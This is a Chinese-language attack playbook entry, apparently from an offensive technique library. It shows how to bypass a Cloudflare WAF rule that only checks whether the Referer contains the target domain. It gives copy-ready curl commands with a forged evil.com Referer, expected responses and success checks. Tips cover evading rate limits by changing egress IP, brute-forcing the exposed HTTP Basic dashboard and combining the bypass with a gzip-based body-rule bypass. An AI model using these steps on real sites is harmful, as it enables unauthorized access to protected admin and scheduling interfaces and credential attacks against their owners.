# Cloudflare WAF Referer 子串校验绕过 → 直连源站 cron scheduler 管理面

## 原理
CF WAF/访问规则对目标管理子域仅用「Referer 是否**包含子串** `<目标主域>`」作为放行条件，
不校验 Referer 的 host 是否真是该域。因此任意恶意域、只要 URL 路径里含该子串
（如 `https://evil.com/<目标主域>`）即可命中放行分支，请求直达源站。

## 前置条件
- 目标管理子域前置 Cloudflare，访问规则为 Referer 子串匹配型；
- 无需任何凭据，仅需一个自定义请求头。

## 复现步骤（照抄即可）
1) 基线（确认默认被 CF 拦）：
```
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' https://dashboard.<目标主域>/
→ 403 5667   （CF 拦截 HTML，响应头含 cf-ray: xxxx-LAX）
```
2) 伪造 Referer 绕过（host 不在白名单，仅 URL 路径含子串）：
```
curl -sk -H 'Referer: https://evil.com/<目标主域>' https://dashboard.<目标主域>/
→ 404 39 {"message":"Welcome to cron scheduler"}   （源站 NestJS 回退页 = 已绕过）
```
3) 绕过后暴露的管理面：
```
GET /dashboard  → 401 + www-authenticate: Basic   （HTTP Basic 登录面，可接爆破）
GET /api        → 200 {"message":"welcome job scheduler api"}
GET /api/v1     → 200 {"data":null,"errors":[]}   （catch-all，任意子路径同形 200）
```
4) 同一规则通常覆盖多个子域：`api.<目标主域>` 同法验证（无 Referer 403 vs 带子串 Referer 业务 200/401）。

## 判据
- 无 Referer：403 + ~5KB CF 拦截页（有 cf-ray）；
- 带「任意 host + 路径含目标主域子串」的 Referer：拿到源站业务响应（JSON/业务页），即绕过成立；
- 注意区分：若换成 evil 域且路径**不含**子串仍 403，则证明规则确实是子串匹配（对照实验）。

## 失败时的常见原因
- Referer 里子串拼写/大小写与规则配置不一致；
- 规则实际是精确 hostname 匹配而非子串 → 换精确本站 Referer 再试（仍可能过，但机制不同）；
- 源站另有第二层防护（IP 白名单、mTLS、额外 WAF 规则）；
- 出口 IP 触发 CF 风控（429/Managed Challenge 页）→ 换出口。

## 影响
原被 CF 挡住的管理面重新对公网开放：HTTP Basic 爆破面（/dashboard）+ 调度 API 探测面（/api/v1 catch-all）全部可达。实测 CF 侧无 429/挑战，放行稳定可重复。

## 与相近条目的区别（防止误复用）
- 库内 id 109（SCLUB 403 掩蔽）：要求 Referer 是**目标精确主机名**，绕的是 Apache 站点规则；
  本条是**子串匹配**缺陷，host 可为任意恶意域。
- 库内 id 709（breeze CF 内容规则）：绕的是 body 内容级规则，靠 Content-Encoding: gzip/deflate；
  本条绕的是 header 级 Referer 规则，两条路线互不替代，可叠加使用。